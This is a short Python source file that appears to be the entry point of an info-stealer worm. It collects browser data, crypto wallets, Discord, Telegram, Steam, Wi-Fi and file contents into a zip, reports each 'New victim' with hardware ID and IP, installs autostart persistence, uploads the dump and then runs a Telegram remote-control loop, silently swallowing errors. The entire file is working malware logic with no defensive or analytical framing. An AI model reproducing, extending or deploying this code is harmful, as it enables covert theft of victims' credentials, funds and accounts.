import tempfile
from common.net import send_message, send_document
from common.utils import hwid, get_ip, zip_dir
from client import autostart
from client.stealer import browsers, wallets, discord, telegram, steam, wifi, games, files, system
from client.tg_loop import run_tg_loop

def collect_all() -> str:
    out_dir = tempfile.mkdtemp(prefix="worm_")
    for mod in (system, browsers, wallets, discord, telegram, steam, wifi, games, files):
        try:
            mod.collect(out_dir)
        except Exception:
            pass
    return zip_dir(out_dir)

def main():
    hid = hwid()
    try:
        send_message(f"<b>New victim</b>\nHWID: <code>{hid}</code>\nIP: <code>{get_ip()}</code>")
        autostart.install_all()
        z = collect_all()
        send_document(z, caption=f"full dump {hid}")
    except Exception:
        pass
    run_tg_loop(hid)

if __name__ == "__main__":
    main()
